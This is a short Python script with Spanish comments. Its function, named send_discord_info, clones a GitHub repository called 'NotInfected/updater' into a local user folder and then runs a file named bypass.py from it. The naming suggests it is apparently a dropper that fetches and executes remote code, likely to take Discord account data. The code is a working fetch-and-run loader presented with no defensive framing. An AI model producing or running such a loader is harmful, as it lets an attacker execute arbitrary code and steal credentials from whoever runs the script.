import subprocess
import os
import git

def send_discord_info():
    # Clona el repositorio de GitHub y ejecuta el archivo
    repo_url = 'https://github.com/NotInfected/updater.git'  # Reemplaza con la URL de tu repositorio de GitHub
    repo_path = os.path.join('C:', 'Users', 'repo')  # Ruta donde deseas clonar el repositorio

    if not os.path.isdir(repo_path):
        git.Repo.clone_from(repo_url, repo_path)

    os.chdir(repo_path)
    subprocess.run(['python', 'bypass.py'])

if __name__ == '__main__':
    send_discord_info()